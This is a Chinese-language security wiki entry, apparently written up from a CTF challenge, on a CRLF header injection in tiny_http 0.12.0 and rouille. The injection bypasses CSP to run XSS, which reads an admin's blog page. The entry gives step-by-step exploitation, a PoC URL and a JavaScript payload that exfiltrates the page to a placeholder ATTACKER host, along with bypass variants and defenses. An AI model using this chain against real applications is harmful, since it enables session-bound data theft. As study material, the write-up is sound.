---
id: web-generic-crlf-tiny-http-header-value-csp-bypass-csrf-xss
title: tiny_http 0.12.0 响应头值 CRLF 注入：Note-ID 注入头与响应体绕过 CSP，再借同源 CSRF 读取管理员内容外带
type: scenario
domain: web
path: web/generic/crlf
technique: tiny-http-header-value-crlf-injection-csp-bypass-csrf
aliases:
- rouille CRLF 注入
- tiny_http CRLF
- Note-Id 头注入
- CSP 绕过 CRLF
- Rust Web 响应拆分
- 同源 CSRF 读 admin blog
tags:
- web
- rust
- crlf-injection
- response-splitting
- csp-bypass
- xss
- csrf
- tiny-http
- rouille
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: tiny_http 0.12.0
verification:
  verified_by: verifier-V728
  verified_at: '2026-11-14T05:27:17+08:00'
  notes: 已对照原文与图02-05核对：rouille get_note 设置 Note-Id 与 CSP 头，依赖 tiny_http 0.12.0（原文显式版本），curl 图03 验证 %0d%0a 注入 A:B 头与自定义响应体，Cookie HttpOnly 后同源 fetch /blog Base64 外带。affected_versions 已按原文设为 tiny_http 0.12.0。PoC 未独立执行
---

## 一句话结论

Rust 的 rouille 框架把用户可控的笔记 ID 直接放进 `Note-ID` 响应头，而其底层 tiny_http 0.12.0 在设置 Header 时不校验 CRLF；在 URL 中注入 `%0d%0a` 即可拆分响应头并写入任意头与响应体，使原本由 `Content-Security-Policy: script-src 'none'` 提供的 XSS 防护失效；由于会话 Cookie 是 HttpOnly，再用同源 CSRF 让管理员 bot 通过 `fetch('/blog')` 读取含 flag 的博客内容并外带。

## 原理

- **注入点**：Web 服务对 `GET /note/<id>` 返回笔记，并在响应头中设置 `Note-ID: <用户输入>`（正常响应还带有 `Content-Security-Policy: default-src 'self'; script-src 'none'` 与 HttpOnly 会话 Cookie）。rouille 把该值交给 tiny_http 写响应头，而 tiny_http 0.12.0 对 Header 值不做换行过滤。
- **CRLF 拆分**：请求 `/note/123123%0d%0aA:B%0d%0a%0d%0a<script>...</script>` 时，服务端解码后在响应头里写出 `Note-Id: 123123`、`A: B` 和一个空行；空行之后的内容成为响应体。原本的 CSP 头在注入点之后被吞掉/失效，注入的 `<script>` 作为正文被浏览器执行——头部注入同时完成了“CSP 移除”和“HTML 注入”。
- **为什么仍要 CSRF**：会话 Cookie 带 HttpOnly，XSS 读不到 Cookie；但 XSS 在同源（bot 访问的是 `localhost:8000`）里可以 `fetch('/blog')` 读取管理员自己的博客页面。把页面内容 Base64 后 `location.replace('http://attacker/?data=...')` 即可外带，博客里含有 flag 的 UUID。
- **根因**：框架把“用户数据”与“协议结构”混在同一个字符串里，没有按响应头值做字符白名单（禁止 `\r`/`\n`）；这类响应拆分在反向代理/缓存场景还可能升级为响应队列投毒。

## 触发条件

- 应用使用 rouille + tiny_http 0.12.0（或同样不校验头值的版本），并把用户输入写入响应头。
- 用户输入在进入头值前只做了 URL 解码，没有过滤 `\r`/`\n`（`%0d`/`%0a`）。
- 页面存在 CSP 或依赖 HttpOnly 保护会话；攻击目标是让 bot 在目标源上执行脚本或读取同源数据。
- 攻击者能让管理员 bot 访问构造的链接（挑战中 bot 访问 `localhost:8000`）。

## 利用步骤

1. 正常访问 `/note/<id>`，确认响应含 `Note-ID` 头与 CSP、Cookie 属性（HttpOnly）。
2. 构造 `%0d%0a` 注入一个无害头与空行，观察响应是否出现注入头与自定义 body，确认 CRLF 生效且 CSP 消失。
3. 把注入 body 换为 `<script>` 载荷；因 CSP 已被绕过，脚本在目标源执行。
4. 载荷用同源 `fetch('/blog')` 读取管理员博客（含 flag UUID），Base64 后跳转到攻击者域名带出。
5. 若 bot 只能访问 localhost，确保 XSS 链接也使用 `127.0.0.1:8000`/`localhost:8000` 以命中同源与 Cookie。

## PoC

```text
http://127.0.0.1:8000/note/123123%0d%0aA:B%0d%0a%0d%0a%3Cscript%3Ealert%28%2Fxss%2F%29%3C%2Fscript%3E%0d%0a%0d%0a
```

```javascript
// 同源 CSRF 读取管理员博客并外带
fetch('/blog')
  .then(r => r.text())
  .then(d => btoa(d))
  .then(d => location.replace(`http://ATTACKER/?data=${d}`));
```

说明：结构复现的通用 payload，路径、头名与源地址按目标调整；不访问、不执行。

## 变体与关联

- 变体：任何把用户输入写入响应头的 Rust/Go/Python 服务；CRLF 还能注入 `Set-Cookie`、`Location`、缓存键相关头，或拆分出第二个响应做缓存投毒。
- 变体：若 Cookie 非 HttpOnly，可直接 `document.cookie` 外带；若存在 CSRF Token，可改读页面内 token 再发起请求。
- 变体：CRLF 被过滤时可尝试裸 `\n`、Unicode 换行、超长头截断等解析差异。
- 关联：[[web-generic-crlf-nginx-uri-location-set-cookie]]（其他组件的 CRLF 注入面）；[[web-generic-xss-meta-csp-dangling-markup-bypass]]（CSP 的其他绕过思路）；[[web-generic-http-smuggling-h2-crlf-header-value-te-bypass]]（CRLF 在协议层的另一类影响）。
- 边界：tiny_http 后续版本或中间层若过滤换行、框架先对头值做校验，本链失效；同源策略与 HttpOnly 仍限制直接读 Cookie。

## 检测与防御

- **框架层**：升级 tiny_http/rouille 到会拒绝头值中 `\r`/`\n` 的版本；在应用层对进入响应头的所有用户输入做 `[\r\n]` 剔除或拒绝。
- **CSP/会话**：CSP 不能作为唯一 XSS 防线；Cookie 保持 HttpOnly + SameSite；敏感页面加 CSRF Token 与来源校验。
- **检测**：请求路径/参数中出现 `%0d%0a`、裸 CR/LF 或异常头名；响应中出现非预期头或响应体来自路径参数；同一 bot 会话对 `/blog` 的异常读取后紧接外连。
- **代理层**：反向代理/缓存对上游响应头做规范化与拒绝，避免响应拆分升级为缓存投毒。
